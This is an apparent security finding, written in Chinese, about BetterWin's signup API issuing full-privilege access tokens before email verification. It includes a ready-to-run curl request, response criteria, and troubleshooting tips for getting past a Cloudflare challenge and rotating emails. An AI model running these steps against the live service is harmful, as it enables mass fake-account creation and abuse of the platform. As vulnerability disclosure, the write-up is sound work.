# BetterWin /user/signup：邮箱未验证即签发完整 accessToken，验证门形同虚设

## 1. 前置
- 零账号；一个任意格式合法邮箱即可（**实测不存在的域名也注册成功**，无 MX 校验）。
- 头：`Content-Type: application/json` + `Origin: https://www.betterwin.com` + `Referer: https://www.betterwin.com/` + 桌面 UA。
- `curl -sk --noproxy '*'`；串行 ≥2s；每轮换新邮箱。

## 2. 请求
```bash
H=https://api.betterwin.com
curl -sk --noproxy '*' -X POST "$H/api/v1/user/signup" \
  -H 'Content-Type: application/json' \
  -H 'Origin: https://www.betterwin.com' -H 'Referer: https://www.betterwin.com/' \
  -d '{"email":"probe<rand>@nonexistent-tld-zz.invalid","password":"Probe!Passw0rd#<rand>",
       "phone":"13800000009","firstName":"Probe","lastName":"X",
       "currency":"USD","dateOfBirth":"1990-01-01"}'
```

## 3. 判据（响应原文逐字段）
- HTTP 200，`data.accessToken` 为 **367 字符完整 JWT**，claim 含 id/email/userName/sessionId/deviceId/iat/exp；
- `data.emailVerificationRequired = false`，`data.result.emailVerified = false`，`data.result.active = true`；
- 用该 token 打 `GET /api/v1/user/user-detail` → 200 / ~11.6KB 完整账号档案（说明会话是**全权限会话**，不是受限临时态）；
- `GET /api/v1/user/get-user-limit` → 200 正常业务数据；
- 复用同邮箱（大小写变体）→ 409 `70105 USER_EXISTS`，证明注册确实落库。

⇒ 结论：邮箱验证既不是建号前置、也不是会话签发前置，攻击者可用任意不可收信地址批量开号并直接持有可用会话。

## 4. 常见失败原因
| 现象 | 原因 |
|---|---|
| 400 `40101 INVALID_INPUT` password `minLength/pattern` | 口令需 ≥5 位且含大写（实测 "1"、"123456" 均被拒） |
| 403 CF 挑战 | 缺 Origin/Referer 或出口风控，重试 2–4 次 |
| 409 `70105 USER_EXISTS` | 邮箱复用，换新邮箱 |
| 500 `Validation isNumeric on phone failed` | phone 传空串，必须给数字 |

## 5. 边界
- 成立：验证门可绕过、会话可直接使用（high）。
- 未证明：未取得他人账号、未做资金类写操作；`dev` 环境同形（签发 token exp 仅 1d，`expiresIn: "1d"`），生产为 ~2.91 天。